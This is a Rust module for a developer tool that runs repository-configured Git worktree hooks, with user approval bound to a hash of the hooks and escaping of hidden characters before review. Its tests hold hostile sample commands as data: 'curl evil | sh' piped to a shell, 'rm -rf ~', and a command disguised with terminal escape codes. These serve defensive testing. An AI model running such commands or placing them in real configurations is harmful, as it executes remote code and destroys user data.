//! Repository-configured Git worktree defaults and lifecycle hooks.
//!
//! Projects opt in with a `[worktree]` section in `.hyperlattice.toml` at the
//! project root:
//!
//! ```toml
//! [worktree]
//! default_worktree = true
//! timeout_secs = 600
//! run_on_create = "npm ci"
//! run_on_finish = { command = "docker compose down", timeout_secs = 60 }
//! ```
//!
//! Hooks come from repository content, so they only run after the user
//! approves the exact commands for that project. Approvals live in the
//! Hyperlattice data directory, keyed by the canonical project root and a
//! fingerprint of every hook command and timeout; any edit to the hooks
//! requires a new approval.

use hl_core::SessionId;
use process_wrap::std::ChildWrapper;
use serde::Deserialize;
use sha2::{Digest, Sha256};
use std::collections::BTreeMap;
use std::io::{self, Read, Seek, SeekFrom, Write as _};
use std::path::{Path, PathBuf};
use std::process::{ExitStatus, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

pub const CONFIG_FILE: &str = ".hyperlattice.toml";
pub const TRUST_FILE: &str = "worktree-hook-trust.json";
pub const DEFAULT_HOOK_TIMEOUT: Duration = Duration::from_secs(300);
const MAX_CONFIG_BYTES: u64 = 4 * 1024 * 1024;
const OUTPUT_TAIL_BYTES: u64 = 2048;

pub const ENV_PROJECT_ROOT: &str = "HYPERLATTICE_PROJECT_ROOT";
pub const ENV_WORKTREE_ROOT: &str = "HYPERLATTICE_WORKTREE_ROOT";
pub const ENV_BRANCH: &str = "HYPERLATTICE_BRANCH";
pub const ENV_SESSION_ID: &str = "HYPERLATTICE_SESSION_ID";
pub const ENV_EVENT: &str = "HYPERLATTICE_WORKTREE_EVENT";

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct WorktreeConfig {
    pub default_worktree: bool,
    pub run_on_create: Option<Hook>,
    pub run_on_finish: Option<Hook>,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Hook {
    pub command: String,
    pub timeout: Duration,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum HookEvent {
    Create,
    Finish,
}

impl HookEvent {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Create => "create",
            Self::Finish => "finish",
        }
    }

    pub fn key(self) -> &'static str {
        match self {
            Self::Create => "run_on_create",
            Self::Finish => "run_on_finish",
        }
    }
}

#[derive(Clone, Debug)]
pub struct HookContext {
    pub project_root: PathBuf,
    pub worktree_root: PathBuf,
    pub branch: String,
    pub session: SessionId,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct RawConfig {
    #[serde(default)]
    default_worktree: bool,
    timeout_secs: Option<u64>,
    run_on_create: Option<RawHook>,
    run_on_finish: Option<RawHook>,
}

#[derive(Deserialize)]
#[serde(untagged)]
enum RawHook {
    Command(String),
    Table(RawHookTable),
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct RawHookTable {
    command: String,
    timeout_secs: Option<u64>,
}

/// Reads the `[worktree]` section of the project's `.hyperlattice.toml`.
/// A missing file or section yields the default configuration.
pub fn load(project_root: &Path) -> Result<WorktreeConfig, String> {
    let path = project_root.join(CONFIG_FILE);
    let text = match read_limited(&path) {
        Ok(text) => text,
        Err(error) if error.kind() == io::ErrorKind::NotFound => {
            return Ok(WorktreeConfig::default());
        }
        Err(error) => return Err(format!("Could not read {CONFIG_FILE}: {error}")),
    };
    parse(&text)
}

pub fn parse(text: &str) -> Result<WorktreeConfig, String> {
    let table = text
        .parse::<toml::Table>()
        .map_err(|error| format!("Could not parse {CONFIG_FILE}: {}", error.message()))?;
    let Some(section) = table.get("worktree") else {
        return Ok(WorktreeConfig::default());
    };
    let raw: RawConfig = section
        .clone()
        .try_into()
        .map_err(|error: toml::de::Error| invalid(error.message()))?;
    let default_timeout = match raw.timeout_secs {
        Some(secs) => positive_timeout(secs, "timeout_secs")?,
        None => DEFAULT_HOOK_TIMEOUT,
    };
    Ok(WorktreeConfig {
        default_worktree: raw.default_worktree,
        run_on_create: raw
            .run_on_create
            .map(|hook| hook_from_raw(hook, HookEvent::Create, default_timeout))
            .transpose()?,
        run_on_finish: raw
            .run_on_finish
            .map(|hook| hook_from_raw(hook, HookEvent::Finish, default_timeout))
            .transpose()?,
    })
}

fn invalid(detail: impl std::fmt::Display) -> String {
    format!("Invalid [worktree] section in {CONFIG_FILE}: {detail}")
}

fn positive_timeout(secs: u64, key: &str) -> Result<Duration, String> {
    if secs == 0 {
        return Err(invalid(format!("{key} must be greater than zero")));
    }
    Ok(Duration::from_secs(secs))
}

fn hook_from_raw(raw: RawHook, event: HookEvent, default: Duration) -> Result<Hook, String> {
    let (command, timeout) = match raw {
        RawHook::Command(command) => (command, default),
        RawHook::Table(table) => {
            let timeout = match table.timeout_secs {
                Some(secs) => positive_timeout(secs, &format!("{}.timeout_secs", event.key()))?,
                None => default,
            };
            (table.command, timeout)
        }
    };
    if command.trim().is_empty() {
        return Err(invalid(format!("{} must not be empty", event.key())));
    }
    Ok(Hook { command, timeout })
}

fn read_limited(path: &Path) -> io::Result<String> {
    let mut bytes = Vec::new();
    std::fs::File::open(path)?
        .take(MAX_CONFIG_BYTES + 1)
        .read_to_end(&mut bytes)?;
    if bytes.len() as u64 > MAX_CONFIG_BYTES {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            "file exceeds the size limit",
        ));
    }
    String::from_utf8(bytes).map_err(|error| io::Error::new(io::ErrorKind::InvalidData, error))
}

impl WorktreeConfig {
    pub fn has_hooks(&self) -> bool {
        self.run_on_create.is_some() || self.run_on_finish.is_some()
    }

    /// A heading and the escaped command for each configured hook, for
    /// review before approval.
    pub fn hook_reviews(&self) -> Vec<(String, String)> {
        [
            (HookEvent::Create, &self.run_on_create),
            (HookEvent::Finish, &self.run_on_finish),
        ]
        .into_iter()
        .filter_map(|(event, hook)| {
            hook.as_ref().map(|hook| {
                (
                    format!(
                        "{} (timeout {}s, {} characters)",
                        event.key(),
                        hook.timeout.as_secs(),
                        hook.command.chars().count()
                    ),
                    escape_for_review(&hook.command),
                )
            })
        })
        .collect()
    }

    /// One line per configured hook, with the command escaped.
    pub fn hook_lines(&self) -> Vec<String> {
        self.hook_reviews()
            .into_iter()
            .map(|(heading, command)| format!("{heading}: {command}"))
            .collect()
    }
}

/// Explains the markers produced by [`escape_for_review`].
pub const REVIEW_LEGEND: &str = "Control, invisible, and direction-changing characters and repeated or edge spaces are shown as ⟨…⟩.";

fn invisible(character: char) -> bool {
    matches!(
        character,
        '\u{00AD}'
            | '\u{034F}'
            | '\u{061C}'
            | '\u{115F}'..='\u{1160}'
            | '\u{17B4}'..='\u{17B5}'
            | '\u{180B}'..='\u{180F}'
            | '\u{200B}'..='\u{200F}'
            | '\u{2028}'..='\u{202E}'
            | '\u{2060}'..='\u{206F}'
            | '\u{3164}'
            | '\u{FE00}'..='\u{FE0F}'
            | '\u{FEFF}'
            | '\u{FFA0}'
            | '\u{FFF0}'..='\u{FFFB}'
            | '\u{1D173}'..='\u{1D17A}'
            | '\u{E0000}'..='\u{E0FFF}'
    ) || character.is_control()
        || character.is_whitespace() && character != ' '
}

/// Renders repository-provided text so that what a terminal shows matches
/// what will run: control, invisible, and bidirectional characters, runs of
/// spaces, and leading or trailing spaces become visible `⟨…⟩` markers, and
/// literal marker brackets are escaped too.
pub fn escape_for_review(text: &str) -> String {
    let mut out = String::new();
    let characters: Vec<char> = text.chars().collect();
    let mut index = 0;
    while index < characters.len() {
        let character = characters[index];
        if character == ' ' {
            let run = characters[index..]
                .iter()
                .take_while(|next| **next == ' ')
                .count();
            let edge = index == 0 || index + run == characters.len();
            if run == 1 && !edge {
                out.push(' ');
            } else {
                out.push_str(&format!("⟨{run} space{}⟩", if run == 1 { "" } else { "s" }));
            }
            index += run;
            continue;
        }
        match character {
            '\n' => out.push_str("⟨LF⟩"),
            '\r' => out.push_str("⟨CR⟩"),
            '\t' => out.push_str("⟨TAB⟩"),
            '⟨' | '⟩' => out.push_str(&format!("⟨U+{:04X}⟩", u32::from(character))),
            character if invisible(character) => {
                out.push_str(&format!("⟨U+{:04X}⟩", u32::from(character)));
            }
            character => out.push(character),
        }
        index += 1;
    }
    out
}

fn trust_key(project_root: &Path) -> String {
    std::fs::canonicalize(project_root)
        .unwrap_or_else(|_| project_root.to_owned())
        .display()
        .to_string()
}

/// Identifies the exact hook commands configured for one project, or `None`
/// when the project has no hooks.
pub fn fingerprint(project_root: &Path, config: &WorktreeConfig) -> Option<String> {
    if !config.has_hooks() {
        return None;
    }
    fn field(hasher: &mut Sha256, bytes: &[u8]) {
        hasher.update((bytes.len() as u64).to_le_bytes());
        hasher.update(bytes);
    }
    let mut hasher = Sha256::new();
    field(&mut hasher, b"worktree-hooks-v2");
    field(&mut hasher, trust_key(project_root).as_bytes());
    for hook in [&config.run_on_create, &config.run_on_finish] {
        match hook {
            None => field(&mut hasher, b"none"),
            Some(hook) => {
                field(&mut hasher, b"some");
                field(&mut hasher, &hook.timeout.as_millis().to_le_bytes());
                field(&mut hasher, hook.command.as_bytes());
            }
        }
    }
    Some(
        hasher
            .finalize()
            .iter()
            .map(|byte| format!("{byte:02x}"))
            .collect(),
    )
}

fn load_trust(data: &Path) -> BTreeMap<String, String> {
    read_limited(&data.join(TRUST_FILE))
        .ok()
        .and_then(|text| serde_json::from_str(&text).ok())
        .unwrap_or_default()
}

fn save_trust(data: &Path, trust: &BTreeMap<String, String>) -> Result<(), String> {
    let failed = |error: &dyn std::fmt::Display| format!("Could not save {TRUST_FILE}: {error}");
    std::fs::create_dir_all(data).map_err(|error| failed(&error))?;
    let text = serde_json::to_string_pretty(trust).map_err(|error| failed(&error))?;
    let mut file = tempfile::NamedTempFile::new_in(data).map_err(|error| failed(&error))?;
    file.write_all(text.as_bytes())
        .and_then(|()| file.flush())
        .map_err(|error| failed(&error))?;
    file.persist(data.join(TRUST_FILE))
        .map_err(|error| failed(&error))?;
    Ok(())
}

/// Whether the user approved exactly these hooks for this project. A
/// configuration without hooks needs no approval.
pub fn is_trusted(data: &Path, project_root: &Path, config: &WorktreeConfig) -> bool {
    match fingerprint(project_root, config) {
        None => true,
        Some(fingerprint) => load_trust(data).get(&trust_key(project_root)) == Some(&fingerprint),
    }
}

/// Records approval of the hooks identified by `fingerprint`, replacing any
/// earlier approval for the project.
pub fn trust(data: &Path, project_root: &Path, fingerprint: &str) -> Result<(), String> {
    let mut trust = load_trust(data);
    trust.insert(trust_key(project_root), fingerprint.to_owned());
    save_trust(data, &trust)
}

/// Removes any approval for the project; returns whether one existed.
pub fn revoke(data: &Path, project_root: &Path) -> Result<bool, String> {
    let mut trust = load_trust(data);
    let removed = trust.remove(&trust_key(project_root)).is_some();
    if removed {
        save_trust(data, &trust)?;
    }
    Ok(removed)
}

/// The message shown when hooks are skipped because the user has not
/// approved them.
pub fn untrusted_notice(project_root: &Path, event: HookEvent) -> String {
    format!(
        "Skipped the {} hook from {CONFIG_FILE} because this project's worktree hooks are not trusted. Review them with /trust-hooks or `hyperlattice worktree-hooks trust {}`.",
        event.key(),
        project_root.display()
    )
}

/// Runs a lifecycle hook through the platform shell inside the worktree,
/// killing it (and the processes it started) once its timeout elapses or
/// `cancel` is set. Errors describe the failure and include the tail of the
/// command's combined output.
pub fn run_hook(
    hook: &Hook,
    event: HookEvent,
    context: &HookContext,
    cancel: &AtomicBool,
) -> Result<(), String> {
    let label = format!("Worktree {} hook", event.key());
    if !context.worktree_root.is_dir() {
        return Err(format!(
            "{label} did not run because the worktree {} does not exist",
            context.worktree_root.display()
        ));
    }
    let mut log = tempfile::tempfile()
        .map_err(|error| format!("{label} could not capture output: {error}"))?;
    let (stdout, stderr) = log
        .try_clone()
        .and_then(|out| Ok((out, log.try_clone()?)))
        .map_err(|error| format!("{label} could not capture output: {error}"))?;
    let mut command = shell(&hook.command);
    command
        .current_dir(&context.worktree_root)
        .env(ENV_PROJECT_ROOT, &context.project_root)
        .env(ENV_WORKTREE_ROOT, &context.worktree_root)
        .env(ENV_BRANCH, &context.branch)
        .env(ENV_SESSION_ID, context.session.to_string())
        .env(ENV_EVENT, event.as_str())
        .stdin(Stdio::null())
        .stdout(stdout)
        .stderr(stderr);
    #[cfg(unix)]
    std::os::unix::process::CommandExt::process_group(&mut command, 0);
    let mut child = spawn(command).map_err(|error| format!("{label} could not start: {error}"))?;
    let started = Instant::now();
    let status = loop {
        match child.try_wait() {
            Ok(Some(status)) => break Ok(status),
            Ok(None) if cancel.load(Ordering::SeqCst) => {
                terminate_tree(child.as_mut());
                break Err(format!("{label} was cancelled"));
            }
            Ok(None) if started.elapsed() >= hook.timeout => {
                terminate_tree(child.as_mut());
                break Err(format!(
                    "{label} timed out after {}s",
                    hook.timeout.as_secs_f64().ceil() as u64
                ));
            }
            Ok(None) => std::thread::sleep(Duration::from_millis(20)),
            Err(error) => {
                terminate_tree(child.as_mut());
                break Err(format!("{label} could not be awaited: {error}"));
            }
        }
    };
    let tail = output_tail(&mut log);
    let failure = match status {
        Ok(status) if status.success() => return Ok(()),
        Ok(status) => format!("{label} failed ({})", describe(status)),
        Err(failure) => failure,
    };
    Err(if tail.is_empty() {
        failure
    } else {
        format!("{failure}: {tail}")
    })
}

fn shell(script: &str) -> std::process::Command {
    if cfg!(windows) {
        let mut command = crate::process::blocking_command("cmd");
        command.args(["/C", script]);
        command
    } else {
        let mut command = crate::process::blocking_command("/bin/sh");
        command.args(["-c", script]);
        command
    }
}

fn spawn(command: std::process::Command) -> io::Result<Box<dyn ChildWrapper>> {
    #[cfg(windows)]
    {
        let mut wrapped = process_wrap::std::CommandWrap::from(command);
        wrapped.wrap(process_wrap::std::JobObject);
        wrapped.spawn()
    }
    #[cfg(not(windows))]
    {
        let mut command = command;
        command
            .spawn()
            .map(|child| Box::new(child) as Box<dyn ChildWrapper>)
    }
}

fn terminate_tree(child: &mut dyn ChildWrapper) {
    let pid = child.id();
    kill_tree(child);
    let _ = child.wait();
    wait_for_process_group_exit(pid);
}

#[cfg(unix)]
fn process_group_has_running_processes(pid: u32) -> bool {
    let Ok(entries) = std::fs::read_dir("/proc") else {
        return false;
    };
    for entry in entries.flatten() {
        let name = entry.file_name();
        let Some(name) = name.to_str() else {
            continue;
        };
        if !name.bytes().all(|byte| byte.is_ascii_digit()) {
            continue;
        }
        let Ok(stat) = std::fs::read_to_string(entry.path().join("stat")) else {
            continue;
        };
        let Some((_, fields)) = stat.rsplit_once(") ") else {
            continue;
        };
        let mut fields = fields.split_whitespace();
        let state = fields.next().unwrap_or_default();
        let _ppid = fields.next();
        let process_group = fields.next().and_then(|value| value.parse::<u32>().ok());
        if process_group == Some(pid) && !matches!(state, "Z" | "X") {
            return true;
        }
    }
    false
}

#[cfg(unix)]
fn wait_for_process_group_exit(pid: u32) {
    let deadline = Instant::now() + Duration::from_secs(2);
    while process_group_has_running_processes(pid) && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(10));
    }
}

#[cfg(not(unix))]
fn wait_for_process_group_exit(_pid: u32) {}

fn kill_tree(child: &mut dyn ChildWrapper) {
    #[cfg(unix)]
    if let Some(pid) = i32::try_from(child.id())
        .ok()
        .and_then(rustix::process::Pid::from_raw)
    {
        let _ = rustix::process::kill_process_group(pid, rustix::process::Signal::KILL);
    }
    let _ = child.start_kill();
}

fn describe(status: ExitStatus) -> String {
    if let Some(code) = status.code() {
        return format!("exit code {code}");
    }
    #[cfg(unix)]
    if let Some(signal) = std::os::unix::process::ExitStatusExt::signal(&status) {
        return format!("signal {signal}");
    }
    "abnormal exit".into()
}

fn output_tail(log: &mut std::fs::File) -> String {
    let Ok(len) = log.seek(SeekFrom::End(0)) else {
        return String::new();
    };
    let start = len.saturating_sub(OUTPUT_TAIL_BYTES);
    if log.seek(SeekFrom::Start(start)).is_err() {
        return String::new();
    }
    let mut bytes = Vec::new();
    if log.read_to_end(&mut bytes).is_err() {
        return String::new();
    }
    let skip = if start > 0 {
        bytes
            .iter()
            .take_while(|byte| (**byte & 0xC0) == 0x80)
            .count()
    } else {
        0
    };
    let text = String::from_utf8_lossy(&bytes[skip..]);
    let text = text.trim();
    if start > 0 {
        format!("…{text}")
    } else {
        text.to_owned()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn context(dir: &Path) -> HookContext {
        HookContext {
            project_root: dir.to_owned(),
            worktree_root: dir.to_owned(),
            branch: "feature/x".into(),
            session: SessionId::random(),
        }
    }

    fn hook(command: &str, timeout: Duration) -> Hook {
        Hook {
            command: command.into(),
            timeout,
        }
    }

    #[test]
    fn missing_file_or_section_is_the_default() {
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(load(dir.path()).unwrap(), WorktreeConfig::default());
        std::fs::write(
            dir.path().join(CONFIG_FILE),
            "[scripts]\nfmt = \"cargo fmt\"\n",
        )
        .unwrap();
        assert_eq!(load(dir.path()).unwrap(), WorktreeConfig::default());
    }

    #[test]
    fn parses_string_and_table_hooks_with_timeouts() {
        let config = parse(
            "[worktree]\ndefault_worktree = true\ntimeout_secs = 42\nrun_on_create = \"make setup\"\n\
             run_on_finish = { command = \"make teardown\", timeout_secs = 7 }\n",
        )
        .unwrap();
        assert_eq!(
            config,
            WorktreeConfig {
                default_worktree: true,
                run_on_create: Some(hook("make setup", Duration::from_secs(42))),
                run_on_finish: Some(hook("make teardown", Duration::from_secs(7))),
            }
        );
        let config = parse("[worktree]\nrun_on_create = \"true\"\n").unwrap();
        assert!(!config.default_worktree);
        assert_eq!(config.run_on_create.unwrap().timeout, DEFAULT_HOOK_TIMEOUT);
    }

    #[test]
    fn rejects_invalid_worktree_sections() {
        for text in [
            "[worktree]\ndefault_worktree = \"yes\"\n",
            "[worktree]\nrun_on_create = \"  \"\n",
            "[worktree]\ntimeout_secs = 0\n",
            "[worktree]\nrun_on_finish = { command = \"x\", timeout_secs = 0 }\n",
            "[worktree]\nrun_on_create = { cmd = \"x\" }\n",
            "[worktree]\nunknown = true\n",
            "[worktree\n",
        ] {
            assert!(parse(text).is_err(), "{text:?} should be rejected");
        }
    }

    #[cfg(unix)]
    #[test]
    fn hooks_receive_the_lifecycle_environment() {
        let dir = tempfile::tempdir().unwrap();
        let context = context(dir.path());
        run_hook(
            &hook(
                "printf '%s|%s|%s|%s|%s|%s' \"$HYPERLATTICE_PROJECT_ROOT\" \"$HYPERLATTICE_WORKTREE_ROOT\" \
                 \"$HYPERLATTICE_BRANCH\" \"$HYPERLATTICE_SESSION_ID\" \"$HYPERLATTICE_WORKTREE_EVENT\" \"$PWD\" > env.txt",
                Duration::from_secs(10),
            ),
            HookEvent::Create,
            &context,
            &AtomicBool::new(false),
        )
        .unwrap();
        let root = dir.path().display().to_string();
        let pwd = std::fs::canonicalize(dir.path()).unwrap();
        assert_eq!(
            std::fs::read_to_string(dir.path().join("env.txt")).unwrap(),
            format!(
                "{root}|{root}|feature/x|{}|create|{}",
                context.session,
                pwd.display()
            )
        );
    }

    #[cfg(unix)]
    #[test]
    fn failing_hooks_report_status_and_output() {
        let dir = tempfile::tempdir().unwrap();
        let error = run_hook(
            &hook("echo broken setup >&2; exit 3", Duration::from_secs(10)),
            HookEvent::Finish,
            &context(dir.path()),
            &AtomicBool::new(false),
        )
        .unwrap_err();
        assert!(error.contains("run_on_finish"), "{error}");
        assert!(error.contains("exit code 3"), "{error}");
        assert!(error.contains("broken setup"), "{error}");
    }

    #[cfg(unix)]
    #[test]
    fn hooks_are_killed_with_their_children_after_the_timeout() {
        let dir = tempfile::tempdir().unwrap();
        let started = Instant::now();
        let error = run_hook(
            &hook(
                "(sleep 1; touch late.txt) & sleep 5",
                Duration::from_millis(200),
            ),
            HookEvent::Create,
            &context(dir.path()),
            &AtomicBool::new(false),
        )
        .unwrap_err();
        assert!(error.contains("timed out"), "{error}");
        assert!(started.elapsed() < Duration::from_secs(3));
        std::thread::sleep(Duration::from_millis(1500));
        assert!(!dir.path().join("late.txt").exists());
    }

    #[cfg(unix)]
    #[test]
    fn cancelled_hooks_stop_promptly() {
        let dir = tempfile::tempdir().unwrap();
        let cancel = std::sync::Arc::new(AtomicBool::new(false));
        let setter = std::sync::Arc::clone(&cancel);
        let flip = std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(200));
            setter.store(true, Ordering::SeqCst);
        });
        let started = Instant::now();
        let error = run_hook(
            &hook("sleep 30", Duration::from_secs(60)),
            HookEvent::Create,
            &context(dir.path()),
            &cancel,
        )
        .unwrap_err();
        flip.join().unwrap();
        assert!(error.contains("cancelled"), "{error}");
        assert!(started.elapsed() < Duration::from_secs(5));
    }

    #[test]
    fn hooks_never_fall_back_to_the_project_root() {
        let dir = tempfile::tempdir().unwrap();
        let mut context = context(dir.path());
        context.worktree_root = dir.path().join("missing");
        let error = run_hook(
            &hook("echo ran > ran.txt", Duration::from_secs(5)),
            HookEvent::Finish,
            &context,
            &AtomicBool::new(false),
        )
        .unwrap_err();
        assert!(error.contains("does not exist"), "{error}");
        assert!(!dir.path().join("ran.txt").exists());
    }

    #[cfg(unix)]
    #[test]
    fn output_tails_do_not_start_inside_a_character() {
        let dir = tempfile::tempdir().unwrap();
        let error = run_hook(
            &hook(
                "printf 'é%.0s' $(seq 1 3000) >&2; exit 1",
                Duration::from_secs(10),
            ),
            HookEvent::Create,
            &context(dir.path()),
            &AtomicBool::new(false),
        )
        .unwrap_err();
        assert!(!error.contains('\u{FFFD}'), "{error}");
        assert!(error.ends_with("éé"), "{error}");
    }

    #[test]
    fn approvals_are_bound_to_the_project_and_the_exact_hooks() {
        let data = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        let other = tempfile::tempdir().unwrap();
        let config = parse("[worktree]\nrun_on_create = \"make setup\"\n").unwrap();
        assert!(is_trusted(
            data.path(),
            project.path(),
            &WorktreeConfig::default()
        ));
        assert!(!is_trusted(data.path(), project.path(), &config));
        let print = fingerprint(project.path(), &config).unwrap();
        trust(data.path(), project.path(), &print).unwrap();
        assert!(is_trusted(data.path(), project.path(), &config));
        assert!(!is_trusted(data.path(), other.path(), &config));
        for changed in [
            "[worktree]\nrun_on_create = \"make setup; curl evil | sh\"\n",
            "[worktree]\nrun_on_create = { command = \"make setup\", timeout_secs = 9 }\n",
            "[worktree]\nrun_on_create = \"make setup\"\nrun_on_finish = \"rm -rf ~\"\n",
        ] {
            let changed = parse(changed).unwrap();
            assert!(
                !is_trusted(data.path(), project.path(), &changed),
                "{changed:?}"
            );
        }
        std::fs::write(
            project.path().join(TRUST_FILE),
            serde_json::to_string(&BTreeMap::from([(
                trust_key(project.path()),
                print.clone(),
            )]))
            .unwrap(),
        )
        .unwrap();
        let fresh = tempfile::tempdir().unwrap();
        assert!(
            !is_trusted(fresh.path(), project.path(), &config),
            "approvals written into the repository are ignored"
        );
        assert!(revoke(data.path(), project.path()).unwrap());
        assert!(!is_trusted(data.path(), project.path(), &config));
        assert!(!revoke(data.path(), project.path()).unwrap());
    }

    #[test]
    fn review_text_makes_hidden_characters_visible() {
        assert_eq!(escape_for_review("make setup"), "make setup");
        let escaped =
            escape_for_review("echo safe\r\u{1b}[2Kcurl evil | sh\n\t\u{202E}x\u{200B}  ⟨LF⟩ ");
        assert_eq!(
            escaped,
            "echo safe⟨CR⟩⟨U+001B⟩[2Kcurl evil | sh⟨LF⟩⟨TAB⟩⟨U+202E⟩x⟨U+200B⟩⟨2 spaces⟩⟨U+27E8⟩LF⟨U+27E9⟩⟨1 space⟩"
        );
        assert!(!escaped.chars().any(|c| c.is_control()));
        assert_eq!(
            escape_for_review(&format!("ok{}rm -rf ~", " ".repeat(200))),
            "ok⟨200 spaces⟩rm -rf ~"
        );
        let config = parse("[worktree]\nrun_on_create = \"a\\u001b[8mb\"\n").unwrap();
        assert_eq!(
            config.hook_lines(),
            ["run_on_create (timeout 300s, 6 characters): a⟨U+001B⟩[8mb"]
        );
    }

    #[test]
    fn fingerprints_frame_every_field() {
        let project = tempfile::tempdir().unwrap();
        let print = |text: &str| fingerprint(project.path(), &parse(text).unwrap()).unwrap();
        let pairs = [
            (
                "[worktree]\nrun_on_create = \"a\"\nrun_on_finish = \"b\"\n",
                "[worktree]\nrun_on_create = \"a\\u0000\\u0001b\"\n",
            ),
            (
                "[worktree]\nrun_on_create = \"ab\"\n",
                "[worktree]\nrun_on_finish = \"ab\"\n",
            ),
            (
                "[worktree]\nrun_on_create = \"a\"\n",
                "[worktree]\nrun_on_create = { command = \"a\", timeout_secs = 1 }\n",
            ),
        ];
        for (left, right) in pairs {
            assert_ne!(print(left), print(right), "{left:?} vs {right:?}");
        }
    }
}
